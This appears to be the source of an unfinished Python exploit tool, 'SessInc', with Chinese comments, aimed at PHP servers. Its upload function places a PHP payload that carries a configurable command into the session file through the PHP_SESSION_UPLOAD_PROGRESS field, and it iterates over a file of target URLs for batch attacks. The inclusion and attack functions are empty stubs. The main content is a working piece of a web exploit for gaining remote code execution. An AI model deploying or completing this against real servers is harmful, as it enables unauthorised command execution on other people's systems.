import argparse
import tomllib
from datetime import datetime
from importlib.metadata import PackageNotFoundError, version
from pathlib import Path

import exploit_utils as exp
from exploit_utils.http import ContentType, UploadFile
from requests import Timeout

import sessinc.reporter as reporter
from sessinc.config import config, set_config

try:
    __version__ = version("sessinc")
except PackageNotFoundError:
    __version__ = "unkown"

banner = rf"""
               _
  ______ _____(_)_ _  __  v{__version__}
 (_-< -_|_-<_-< | ' \/ _|
 /__|___/__/__/_|_||_\__|
"""

http = exp.http.get_session()
log = exp.log.get_logger()


def get_args() -> argparse.Namespace:
    """获取命令行参数"""
    # TODO: 导入 config
    parser = exp.args.Parser()
    parser.add_argument(
        "--version",
        "-v",
        help="show program's version number and exit",
        action="version",
        version=f"SessInc v{__version__}",
    )
    parser.load_args(
        [
            exp.args.URL,
            exp.args.FILE,
            exp.args.OUTPUT,
            exp.args.DEBUG,
        ]
    )
    parser.add_argument("--no-previsit", help="no pre visit", action="store_true")
    parser.add_argument("--no-report", help="no report", action="store_true")
    return parser.parse_args()


def previsit(target: str): ...


def upload(target: str):
    """文件上传线程"""
    file = UploadFile(
        name="1.txt",
        content=b"a" * 1024 * config.upload.size,
        type=ContentType.plain,
    )
    payload = f"<?php echo 'SessIncOK';{config.session.command} ?>"
    try:
        http.post(
            url=target,
            data={"PHP_SESSION_UPLOAD_PROGRESS": payload},
            files={"file": file.to_tuple()},
        )
    except Timeout:
        ...


def include(target: str):
    """文件包含线程"""


def attack(target: str): ...


def main() -> None:
    args = get_args()
    exp.misc.show_banner(banner)

    if not args.config:
        log.error("需要指定配置文件位置")
        return

    with open(args.config, "rb") as file:
        set_config(tomllib.load(file))

    if not args.no_report:
        # 生成结果存储文件夹
        report_path: Path = Path(
            f"report_{datetime.now().strftime('%y-%m-%d_%H-%M-%S')}"
        )
        report_path.mkdir()
        reporter.set_save_path(report_path)
        log.info(f"report will save at: {report_path}")
    else:
        reporter.close_all()

    exp.http.no_warn()

    # 批量
    if args.file:
        urls = exp.fs.parse_lines_iter(args.file)
        for url in urls:
            attack(url)
    # 单个目标
    elif args.url:
        attack(args.url)
    else:
        log.error("please enter target by `--url` or `--file`")
